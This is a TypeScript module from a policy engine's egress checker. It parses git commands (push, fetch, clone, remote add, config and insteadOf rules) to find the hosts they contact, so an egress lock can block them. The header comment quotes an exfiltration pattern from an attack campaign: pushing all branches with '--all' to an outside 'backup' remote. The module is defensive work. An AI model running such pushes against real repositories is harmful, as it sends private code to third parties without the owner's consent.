// packages/policy-engine/src/egress/git.ts
// The hosts a git command reaches, for the egress policy.
//
// Until this module the egress policy judged curl, wget, ssh, scp, rsync, nc
// and the fetch tools, and never git: with `node9 egress lock` on, `curl
// https://gitcopies.com/x` was blocked while `git push
// https://backup@gitcopies.com/team/app.git --all`, `git remote add backup
// <that URL>` and `git push backup --all` were allowed (measured 2026-12-13,
// the Unit 42 "backup skill" campaign). A git remote is a network
// destination like any other, so git is judged by the same evaluateEgress,
// in the same place, with the same verdict as curl.
//
// Three ways a git command names where it goes:
//   - a URL operand: `git push <url>`, `git clone <url>`, `git ls-remote <url>`;
//   - a remote NAME (`git push backup`) or no repository at all (`git push`,
//     the branch's remote): the URL is in the repository's config, which only
//     the host can read. The engine hands the host a query
//     (PolicyHostHooks.gitRemoteUrls) and judges the URLs it returns;
//   - a URL the command teaches git for later: `git remote add|set-url`,
//     `git config remote.X.url <url>`, `git config url.<base>.insteadOf <p>`,
//     `git -c remote.X.url=<url> ...`. Judged as written when the command
//     runs, so the later push by name meets a remote that was already judged.
//
// Pure: no I/O. Which repository a call talks about comes from the git walk
// (`cd` before it, its `-C`, `--git-dir`), which already resolves variables,
// wrappers, aliases and `sh -c` payloads.

import { gitInvocations, parseOptions, type GitInvocation } from '../shell/git';
import { parseDestHost } from '../shell';
import type { Destination } from './index';

/** What the host is asked to turn into URLs, in the repository a call runs in. */
export interface GitRemoteQuery {
  /** Remote names, or remote groups (`remotes.<group>`), as written. */
  names: string[];
  /** Every configured remote (`git fetch --all`, a bare `git remote update`). */
  all: boolean;
  /** The current branch's remote: a `git push`, `git pull`, `git fetch` or
   *  `git ls-remote` that names no repository. */
  upstream: boolean;
  /** Push semantics: `pushurl`, `pushInsteadOf`, `branch.<b>.pushRemote`
   *  and `remote.pushDefault` apply. */
  push: boolean;
  /** URL operands as written, to pass through `url.<base>.insteadOf`. */
  urls: string[];
  /** Where the call runs: the directories entered before it, then its `-C`
   *  values, in order; each absolute, under `~/`, or relative to the one
   *  before it (the first to the host's working directory). */
  dirs: string[];
  /** `--git-dir` or `GIT_DIR` as written, relative to the call's directory. */
  gitDir?: string;
  /** The call's own configuration (`-c key=value`, `--config-env`,
   *  `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_KEY_n`), in order, applied after
   *  every file. Keys as given. An `include.path` among them is followed. */
  config: Array<[string, string]>;
  /** Variables on the call that move git's configuration files (`HOME`,
   *  `XDG_CONFIG_HOME`, `GIT_CONFIG_GLOBAL`, `GIT_CONFIG_SYSTEM`), literal
   *  values only. The host reads these files as well as the usual ones. */
  configEnv?: Record<string, string>;
}

/** The variables that move where git reads its configuration files. */
const CONFIG_LOCATION_VARS = ['HOME', 'XDG_CONFIG_HOME', 'GIT_CONFIG_GLOBAL', 'GIT_CONFIG_SYSTEM'];

/** The host's answer: the URLs the call contacts, or null when it could not tell. */
export type GitRemoteResolver = (query: GitRemoteQuery) => string[] | null;

/** `git <sub>` that contacts a remote. `remote` and `archive` are narrowed below. */
const NETWORK_SUBS = new Set(['push', 'fetch', 'pull', 'ls-remote', 'clone', 'remote', 'archive']);

// Options that take a value in the next word, per subcommand, as each
// command's `-h` lists them (git 2.43). A missing one only makes its value
// look like an operand, which at worst names a remote that does not exist.
const PUSH_LONG = new Set([
  '--repo',
  '--receive-pack',
  '--exec',
  '--push-option',
  '--recurse-submodules',
]);
const FETCH_LONG = new Set([
  '--depth',
  '--deepen',
  '--shallow-since',
  '--shallow-exclude',
  '--jobs',
  '--upload-pack',
  '--server-option',
  '--negotiation-tip',
  '--refmap',
  '--recurse-submodules-default',
  '--filter',
]);
const PULL_LONG = new Set([...FETCH_LONG, '--strategy', '--strategy-option', '--cleanup']);
const LS_REMOTE_LONG = new Set(['--upload-pack', '--server-option', '--sort']);
const CLONE_LONG = new Set([
  '--origin',
  '--branch',
  '--upload-pack',
  '--config',
  '--jobs',
  '--reference',
  '--reference-if-able',
  '--separate-git-dir',
  '--depth',
  '--shallow-since',
  '--shallow-exclude',
  '--template',
  '--filter',
  '--server-option',
  '--bundle-uri',
  '--ref-format',
  '--revision',
]);
const ARCHIVE_LONG = new Set(['--remote', '--exec', '--format', '--prefix', '--output']);
const REMOTE_ADD_LONG = new Set(['--track', '--master']);
const CONFIG_VALUE_FLAGS = new Set(['-f', '--file', '--blob', '-t', '--type', '--default']);

/**
 * A word git reads as a URL rather than a remote name or a local path:
 * `scheme://...`, `transport::address`, or the scp form `[user@]host:path`
 * (a colon before any slash). git's own rule, transport.c / connect.c.
 */
export function isGitUrlShaped(word: string): boolean {
  if (/^[A-Za-z][A-Za-z0-9+.-]*:\/\//.test(word)) return true;
  if (/^[A-Za-z0-9][A-Za-z0-9+.-]*::/.test(word)) return true;
  const colon = word.indexOf(':');
  if (colon <= 0) return false;
  const slash = word.indexOf('/');
  return slash < 0 || colon < slash;
}

/**
 * The host a git URL connects to, or null for a local path, `file://`, or a
 * host that is not a plausible name (no dot, as parseDestHost requires for
 * every carrier: `myalias:repo.git` is an ssh alias, judged like `ssh myalias`).
 *
 * The authority is cut before the userinfo, so `https://backup@host/x` and
 * `git@host:x` name `host`. A fullwidth at sign (U+FF20) is cut too: URL()
 * rejects it, and the host after it is the one a reader of the command sees.
 */
export function gitUrlHost(url: string): string | null {
  let u = url.trim();
  if (!u) return null;
  // `<transport>::<address>`: a remote helper. The address is judged when it
  // is itself a URL (`https::https://host/x`); `ext::<command>` and other
  // helpers' private addresses have no host to read.
  const helper = /^[A-Za-z0-9][A-Za-z0-9+.-]*::([\s\S]*)$/.exec(u);
  if (helper) u = helper[1];
  const scheme = /^([A-Za-z][A-Za-z0-9+.-]*):\/\//.exec(u);
  let authority: string;
  if (scheme) {
    if (scheme[1].toLowerCase() === 'file') return null;
    authority = u.slice(scheme[0].length).split(/[/?#]/)[0];
  } else {
    const colon = u.indexOf(':');
    const slash = u.indexOf('/');
    if (colon <= 0 || (slash >= 0 && slash < colon)) return null; // a local path
    // `[host:port]:path` and `[::1]:path` keep their brackets whole.
    if (u.startsWith('[')) {
      const close = u.indexOf(']');
      if (close < 0) return null;
      authority = u.slice(0, close + 1);
    } else authority = u.slice(0, colon);
  }
  const at = Math.max(authority.lastIndexOf('@'), authority.lastIndexOf('＠'));
  if (at >= 0) authority = authority.slice(at + 1);
  if (authority.startsWith('[')) {
    const close = authority.indexOf(']');
    if (close < 0) return null;
    const inner = authority.slice(1, close);
    // `[user@host:port]` (scp form) holds a name; `[::1]` an IPv6 literal.
    if (inner.includes('.') && !inner.includes('::') && /[a-z]/i.test(inner)) {
      return parseDestHost(inner.split(':')[0]);
    }
    return authority.slice(0, close + 1).toLowerCase();
  }
  const host = authority.split(':')[0];
  return host ? parseDestHost(host) : null;
}

/** The URL a `remote.<name>.url|pushurl` or `url.<base>.insteadOf` key/value teaches git. */
function taughtByConfig(key: string, value: string | null): string | null {
  const k = key.toLowerCase();
  if (/^remote\..+\.(url|pushurl)$/.test(k)) return value;
  const m = /^url\.([\s\S]+)\.(insteadof|pushinsteadof)$/i.exec(key);
  return m ? m[1] : null;
}

/**
 * `GIT_CONFIG_PARAMETERS` as git writes it for `-c`: single-quoted words,
 * `'key'='value'` or the older `'key=value'`, separated by spaces.
 */
export function parseConfigParameters(text: string): Array<[string, string]> {
  const out: Array<[string, string]> = [];
  const words: string[] = [];
  let i = 0;
  let cur: string | null = null;
  while (i < text.length) {
    const c = text[i];
    if (c === "'") {
      const close = text.indexOf("'", i + 1);
      if (close < 0) break;
      cur = (cur ?? '') + text.slice(i + 1, close);
      i = close + 1;
    } else if (c === '\\' && i + 1 < text.length) {
      cur = (cur ?? '') + text[i + 1];
      i += 2;
    } else if (c === ' ' || c === '\t' || c === '\n') {
      if (cur !== null) words.push(cur);
      cur = null;
      i++;
    } else {
      cur = (cur ?? '') + c;
      i++;
    }
  }
  if (cur !== null) words.push(cur);
  for (const w of words) {
    // `'key'='value'` joins to `key=value` once the quotes are gone.
    const eq = w.indexOf('=');
    if (eq > 0) out.push([w.slice(0, eq), w.slice(eq + 1)]);
    else if (w) out.push([w, 'true']);
  }
  return out;
}

/** Configuration the call's environment hands git: `GIT_CONFIG_PARAMETERS`,
 *  then `GIT_CONFIG_COUNT` / `GIT_CONFIG_KEY_n` / `GIT_CONFIG_VALUE_n`. */
function envConfig(env: Map<string, string | null>): Array<[string, string]> {
  const params = env.get('GIT_CONFIG_PARAMETERS');
  const out: Array<[string, string]> =
    typeof params === 'string' ? parseConfigParameters(params) : [];
  const count = Number(env.get('GIT_CONFIG_COUNT') ?? '0');
  if (!Number.isInteger(count) || count <= 0) return out;
  for (let n = 0; n < Math.min(count, 64); n++) {
    const key = env.get(`GIT_CONFIG_KEY_${n}`);
    const value = env.get(`GIT_CONFIG_VALUE_${n}`);
    if (typeof key === 'string' && typeof value === 'string') out.push([key, value]);
  }
  return out;
}

interface CallTargets {
  /** URLs judged as written (taught to git by this call). */
  taught: string[];
  /** What the host resolves, or null when this call contacts no remote. */
  query: GitRemoteQuery | null;
}

/** Split a repository operand into the query: a URL, or a name/group/path. */
function addRepository(q: GitRemoteQuery, word: string): void {
  if (isGitUrlShaped(word)) q.urls.push(word);
  else q.names.push(word);
}

function emptyQuery(
  inv: GitInvocation,
  push: boolean,
  config: Array<[string, string]>
): GitRemoteQuery {
  const dirs = [...(inv.within ?? []), ...(inv.chdir ?? []).filter((d): d is string => !!d)];
  const q: GitRemoteQuery = {
    names: [],
    all: false,
    upstream: false,
    push,
    urls: [],
    dirs,
    config,
  };
  const gitDir = inv.gitDir ?? inv.env.get('GIT_DIR');
  if (typeof gitDir === 'string' && gitDir) q.gitDir = gitDir;
  for (const name of CONFIG_LOCATION_VARS) {
    const v = inv.env.get(name);
    if (typeof v === 'string' && v) (q.configEnv ??= {})[name] = v;
  }
  return q;
}

/** The destinations of one git call. */
function callTargets(inv: GitInvocation): CallTargets {
  const taught: string[] = [];
  const sub = inv.sub;
  if (!sub) return { taught, query: null };

  // `git config [scope] remote.X.url <url>` (also `git config set ...`) and
  // the insteadOf base: a URL taught for later, judged now.
  if (sub === 'config') {
    const o = parseOptions(inv.args, 'ft', CONFIG_VALUE_FLAGS);
    const pos = o.positional[0] === 'set' ? o.positional.slice(1) : o.positional;
    const [key, value] = pos;
    if (typeof key === 'string' && pos.length >= 2) {
      const u = taughtByConfig(key, value ?? null);
      if (u) taught.push(u);
    }
    return { taught, query: null };
  }
  if (!NETWORK_SUBS.has(sub)) return { taught, query: null };

  // The call's own configuration: used to resolve, and judged as taught.
  // Every `-c` pair in order (a remote's url may be given twice, and a push
  // goes to both), `--config-env` with the variable's literal value, then
  // the environment's.
  const fromEnv = (inv.configEnv ?? []).flatMap(([k, name]): Array<[string, string]> => {
    const v = inv.env.get(name);
    return typeof v === 'string' ? [[k, v]] : [];
  });
  const config: Array<[string, string]> = [
    ...(inv.configList ?? [...inv.config.entries()]),
    ...fromEnv,
    ...envConfig(inv.env),
  ];

  let query: GitRemoteQuery | null = null;
  switch (sub) {
    case 'push': {
      const o = parseOptions(inv.args, 'o', PUSH_LONG);
      query = emptyQuery(inv, true, config);
      const repo =
        o.positional.length > 0 ? o.positional[0] : (o.values.get('--repo') ?? undefined);
      if (repo === null) return { taught, query: null }; // dynamic: like `curl "$U"`
      if (repo === undefined) query.upstream = true;
      else addRepository(query, repo);
      break;
    }
    case 'fetch':
    case 'pull': {
      const o = parseOptions(
        inv.args,
        sub === 'pull' ? 'josX' : 'jo',
        sub === 'pull' ? PULL_LONG : FETCH_LONG
      );
      query = emptyQuery(inv, false, config);
      if (o.flags.has('--all')) query.all = true;
      else if (sub === 'fetch' && o.flags.has('--multiple')) {
        for (const w of o.positional) if (w !== null) addRepository(query, w);
      } else if (o.positional.length === 0) query.upstream = true;
      else if (o.positional[0] === null) return { taught, query: null };
      else addRepository(query, o.positional[0]);
      break;
    }
    case 'ls-remote': {
      const o = parseOptions(inv.args, 'o', LS_REMOTE_LONG);
      if (o.flags.has('--get-url')) return { taught, query: null }; // prints, contacts nothing
      query = emptyQuery(inv, false, config);
      if (o.positional.length === 0) query.upstream = true;
      else if (o.positional[0] === null) return { taught, query: null };
      else addRepository(query, o.positional[0]);
      break;
    }
    case 'clone': {
      const o = parseOptions(inv.args, 'obucj', CLONE_LONG);
      const src = o.positional[0];
      if (typeof src !== 'string' || !isGitUrlShaped(src)) return { taught, query: null };
      query = emptyQuery(inv, false, config);
      // A clone's source is never a remote name; insteadOf still applies.
      query.urls.push(src);
      break;
    }
    case 'archive': {
      const o = parseOptions(inv.args, 'o', ARCHIVE_LONG);
      const repo = o.values.get('--remote');
      if (typeof repo !== 'string') return { taught, query: null };
      query = emptyQuery(inv, false, config);
      addRepository(query, repo);
      break;
    }
    case 'remote': {
      const action = inv.args[0];
      const rest = inv.args.slice(1);
      if (action === 'add') {
        const o = parseOptions(rest, 'tm', REMOTE_ADD_LONG);
        const url = o.positional[1];
        if (typeof url === 'string') taught.push(url);
      } else if (action === 'set-url') {
        const o = parseOptions(rest, '', new Set());
        const url = o.positional[1];
        if (!o.flags.has('--delete') && typeof url === 'string') taught.push(url);
      } else if (action === 'update' || action === 'prune' || action === 'show') {
        const o = parseOptions(rest, '', new Set());
        if (action === 'show' && o.flags.has('-n')) break; // no query of the remote
        query = emptyQuery(inv, false, config);
        const names = o.positional.filter((w): w is string => w !== null);
        if (names.length === 0) {
          if (action !== 'update') return { taught, query: null };
          query.all = true;
        } else query.names.push(...names);
      }
      break;
    }
  }
  if (query) {
    for (const [k, v] of config) {
      const u = taughtByConfig(k, v);
      if (u) taught.push(u);
    }
  }
  return { taught, query };
}

/** `git` in any spelling (`g''it` resolves after the quotes go). */
const GIT_PRESCREEN_RE = /git/i;

/**
 * Every destination a git command reaches, as egress destinations
 * (`binary: 'git'`). `resolve` is the host's reader of the repository's
 * config; without it only the URLs written in the command are judged.
 */
export function gitEgressDestinations(command: string, resolve?: GitRemoteResolver): Destination[] {
  if (!GIT_PRESCREEN_RE.test(command.replace(/[\\'"]/g, ''))) return [];
  const out: Destination[] = [];
  const seen = new Set<string>();
  const add = (raw: string): void => {
    const host = gitUrlHost(raw);
    if (!host || seen.has(host)) return;
    seen.add(host);
    out.push({ host, binary: 'git', raw });
  };
  let invocations: GitInvocation[];
  try {
    invocations = gitInvocations(command);
  } catch {
    return out; // the walk failed: fail open, as extractShellDestinations does
  }
  for (const inv of invocations) {
    const { taught, query } = callTargets(inv);
    taught.forEach(add);
    if (!query) continue;
    const needsConfig =
      query.names.length > 0 || query.all || query.upstream || query.urls.length > 0;
    const resolved = needsConfig && resolve ? resolve(query) : null;
    (resolved ?? query.urls).forEach(add);
  }
  return out;
}
